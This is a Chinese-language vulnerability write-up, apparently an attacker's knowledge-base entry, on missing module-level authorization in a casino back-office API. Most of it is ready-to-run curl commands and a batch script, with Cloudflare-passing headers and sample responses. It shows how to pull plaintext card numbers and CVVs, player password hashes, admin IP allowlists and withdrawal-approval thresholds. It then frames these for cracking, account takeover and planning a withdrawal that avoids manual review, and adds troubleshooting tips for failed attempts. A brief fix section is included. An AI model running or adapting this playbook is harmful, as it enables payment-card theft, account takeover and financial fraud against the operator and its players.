# bo-api 管理端读接口 BFLA（通用模式）— 端点差分矩阵

## 结论

`bo-api.<主域>/api/v1/*` 的管理端 GET 路由，鉴权链只有两层：

1. `Authorization: Bearer <token>` 是否为**有效管理员令牌**（无 token → 403 UnAuthorize 3018）
2. 路由归属的环境隔离（玩家 JWT → 403）

**缺第三层：该管理员是否被授予目标模块的 permission。** 前端菜单/按钮是按
`permission` 对象里的模块键做门控的，但后端 Controller 没有对应的模块级 guard，
于是后端权限面 ≫ 前端展示面。

实测：`adminUserId=2`（qaadmin，role=Admin level=2）的 permission 对象只有

```
AMOE / Administrator / AffiliateModule / AppConfiguration / Bonus /
CasinoManagement / ChatModule / ContentManagement / CountriesStates /
FraudDetection[] / Packages / PaymentGateway[T] / PlayerEngagement /
Players / Reports[R]
```

`Support`、`TicketManagement`、`GlobalSettings`、`SystemSettings`、
`Dashboard`、`IPSetting`、`Settings` **七个键全部不存在**，但下列读接口全部 200，
且响应体与全权 `adminUserId=72` 的令牌逐字节一致（`/settings` 两者均 1076B）。

## 前置

- 任一有效 bo-api 管理端 Bearer token（不要求拥有目标模块权限）
- 过 Cloudflare：浏览器 UA + `Origin/Referer: https://bo.<主域>/`
- `curl --noproxy '*'` 直连
- 角色/权限矩阵取自 `GET /api/v1/admin/details?adminUserId=<ID>`

## 复现

### 0) 权限基线

```bash
BASE='https://bo-api.<主域>'
TOKEN='<低权限 admin accessToken>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
H=(-H "Authorization: Bearer $TOKEN" -H "User-Agent: $UA" \
   -H "Origin: https://bo.<主域>" -H "Referer: https://bo.<主域>/")

curl -sk --noproxy '*' "$BASE/api/v1/admin/details?adminUserId=2" "${H[@]}"
# 200 {"data":{"adminDetails":{"adminUserId":2,"adminRoleId":2,"permission":{...}}}}
# 判据：permission 中缺少本次要打的模块键
```

### 1) 越权读全局设置（无 GlobalSettings / SystemSettings / Settings）

```bash
curl -sk --noproxy '*' "$BASE/api/v1/settings" "${H[@]}"
# 200 {"data":{"message":"Success","globalSetting":[
#   {"key":"KILL_SWITCH","value":{}},
#   {"key":"WITHDRAWAL_LIMITS","value":{"minAmount":100,"maxAmountWithoutRequest":1}},
#   {"key":"SITE_INFORMATION", ...}]}}
# 拿到：提现最小额、免人工审批阈值、止血开关状态
```

### 2) 越权读全局安全配置（无 GlobalSettings / IPSetting）

```bash
curl -sk --noproxy '*' "$BASE/api/v1/emailDomain/all" "${H[@]}"
# 200 {"data":{"emailDomainData":{"count":7,"rows":[{"domain":"trueigtech.com"},{"domain":"gmail.com"},...]}}}
# 这 7 条是 OTP 注册/改密允许的邮箱域——直接决定能否批量注册小号

curl -sk --noproxy '*' "$BASE/api/v1/ipAddress/all" "${H[@]}"
# 200 {"data":{"ipAddressData":{"count":22,"rows":[
#   {"name":"<运维团队>","ipAddress":"<运维出口IP>","adminId":1},
#   {"name":"Support role","ipAddress":"<Support 出口IP>"}, ...]}}}
# 拿到后台访问白名单来源 IP，可规划白名单绕过/定位办公出口
```

### 3) 越权读财务看板（无 Dashboard / Reports 写权限）

```bash
curl -sk --noproxy '*' "$BASE/api/v1/reports/dashboard-summary" "${H[@]}"
# 200 {"data":{"data":[{"date":"2026-11-02","wagered":"14762.49",
#   "purchased":"419.80","redeemed":"665.00", ...}]}}
# 拿到每日投注/充值/提现/净额，用于评估池子规模
```

### 4) 越权读工单与出款单（无 Support / TicketManagement）

```bash
curl -sk --noproxy '*' "$BASE/api/v1/crm/tickets?page=1&limit=2" "${H[@]}"
# 200 工单列表（全量导出手法见 kb:1096）

curl -sk --noproxy '*' "$BASE/api/v1/reports/withdraw-requests?page=1&limit=2" "${H[@]}"
# 200 totalPages=1266
# rows 内含完整 cardNumber（PAN 明文）、cardSecurityCode（CVV 明文）、
# 持卡人姓名、玩家邮箱、状态（Pending/...）
# 实测样本：Pending 单 cardNumber=<PAN-REDACTED>、cardSecurityCode=<CVV-REDACTED>
```

### 5) 越权读玩家表与角色矩阵

```bash
curl -sk --noproxy '*' "$BASE/api/v1/user/all?page=1&limit=2" "${H[@]}"
# 200 返回玩家邮箱 + password="$2b$10$..."（bcrypt，可离线爆破）
# 为什么重要：拿到全站邮箱域 + 哈希 → 撞库/离线爆破 → 玩家端接管 → 走提现面

curl -sk --noproxy '*' "$BASE/api/v1/admin/roles" "${H[@]}"
# 200 返回全部 4 个角色 × 完整权限矩阵 → 知道该给哪个模块键"补"一个同名 admin
```

### 6) 三组对照（判据的必需项）

```bash
# a) 低权限 token：200 + 真实数据
# b) 全权 token  ：200 + 响应体与 a 完全一致（无按人裁剪）
# c) 无 token    ：403 {"data":{},"errors":{"statusCode":403,
#                     "error":"UnAuthorize","message":"Unauthorized ","code":3018}}
```

三条同时成立 ⇒ **登录校验有效，缺口在 function-level 授权**，即 BFLA。

## 批量差分方法（可复用模板）

```bash
# 准备同一批 URL 清单 urls.txt（每行一个路径）
# 三组 token：TOK_LOW / TOK_FULL / 空
while read -r u; do
  for tag in LOW FULL NONE; do
    case $tag in
      LOW)  AUTH=(-H "Authorization: Bearer $TOK_LOW") ;;
      FULL) AUTH=(-H "Authorization: Bearer $TOK_FULL") ;;
      NONE) AUTH=() ;;
    esac
    code=$(curl -sk --noproxy '*' -o "out_${tag}_$(echo "$u"|tr '/?=&' '____').json" \
      -w '%{http_code}' "$BASE$u" "${AUTH[@]}" -H "User-Agent: $UA" \
      -H "Origin: https://bo.<主域>" -H "Referer: https://bo.<主域>/")
    echo "$tag $code $u"
  done
done < urls.txt | tee matrix.txt

# 判据：筛出 LOW=200 且 FULL=200 的路径；
#       若出现「LOW=403 且 FULL=200」说明该路由 guard 正常，是阴性样本。
```

实测口径：76 个 GET 端点 × 3 组对照，**未出现任一「LOW 403 而 FULL 200」的反例**，
即读面普遍缺模块级授权，不是单点个例。

## 影响

- 一个被接管的**任意低权限后台会话**即可横跨 7 个模块，拿到：
  止血开关与提现限额、OTP 邮箱域白名单、后台 IP 白名单、
  财务日汇总、全部玩家工单、出款单明文 PAN/CVV、玩家 bcrypt 哈希、角色权限矩阵。
- 对「打到出金」的直接价值：`/settings` 给出提现审批阈值（低于该值免人工），
  `/reports/withdraw-requests` 给出真实出款单结构与通道字段，
  `/ipAddress/all` 给出后台白名单来源，三者叠加即可规划一笔不被人工复核的出款。

## 修复方向

在 NestJS 侧用**统一的路由→模块键映射表**挂 guard（如
`@RequirePermission('GlobalSettings')`），并加 CI 检查：
新增 Controller 未声明 permission 即构建失败。仅靠全局「管理员已登录」中间件
和前端菜单门控是不够的。

## 关联条目

- `kb:1096` — 同一根因，仅限 `crm/tickets` + `crm/ticket/message` 全量导出
- `kb:1097` — 同一根因的**写**面：`WITHDRAWAL_LIMITS` 可被无权限 admin 改写；
  `POST /wallet/reject/withdrawal` 完全未鉴权

## 失败排查

| 现象 | 原因 |
|---|---|
| 403 UnAuthorize(3018) | token 过期/无效，或该 admin 被禁用 |
| Cloudflare 验证页（~5.6KB HTML） | UA 不是浏览器，或 Origin/Referer 不是 `https://bo.<主域>/` |
| 低权限与全权都 403 | 该模块 guard 已补上，换其它只读路由（报表/配置/导出/角色） |
| 返回空数组 / totalPages=0 | limit 被服务端封顶，改 `page`/`pageSize` 翻页 |
| 200 但字段被裁剪 | 后端按角色做了字段级过滤，此时需要找「全权角色同名」账号 |
